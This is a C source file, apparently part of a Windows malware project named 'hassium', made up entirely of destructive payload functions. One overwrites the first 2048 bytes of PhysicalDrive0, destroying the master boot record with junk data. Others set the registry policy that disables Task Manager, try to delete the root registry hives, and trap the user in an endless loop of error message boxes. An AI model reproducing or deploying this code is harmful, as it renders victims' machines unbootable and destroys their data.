#include "hassium.h"

BOOL
WINAPI
OverwriteMBR(VOID) {
	DWORD NumberOfBytesWritten;
	HANDLE hDisk = CreateFileA("\\\\.\\PhysicalDrive0", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
	CHAR Bootloader[2048];
	SetFilePointer(hDisk, NULL, 0, FILE_BEGIN);
	for (INT i = 0; i < sizeof(Bootloader); i++)
	{
		Bootloader[i] ^= 0x35C;
	}	
	WriteFile(hDisk, Bootloader, sizeof(Bootloader), &NumberOfBytesWritten, NULL);
	CloseHandle(hDisk);
	return TRUE;
}

BOOL
WINAPI
DisableTaskManager(VOID) {
	HKEY hKey;
	DWORD dwNumAccess = 1;
	if (RegCreateKeyExA(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS)
	{
		RegSetValueExA(hKey, "DisableTaskMgr", 0, REG_DWORD, (LPBYTE)&dwNumAccess, sizeof(DWORD));
	}
	RegCloseKey(hKey);
	return TRUE;
}

VOID
WINAPI
Extra(VOID)
{
	HKEY hKeys[] = { HKEY_CURRENT_USER, HKEY_CLASSES_ROOT, HKEY_CURRENT_CONFIG, HKEY_USERS };
	INT nCount = sizeof(hKeys) / sizeof(hKeys[0]);
	for (INT i = 0; i < nCount; i++) 
	{
		SHDeleteKeyW(hKeys[i], 0);
	}
}

VOID
WINAPI
Message(VOID)
{
	for (;;)
	{
		MessageBoxA(NULL, "", "", MB_ABORTRETRYIGNORE | MB_ICONERROR | MB_RTLREADING);
	}
}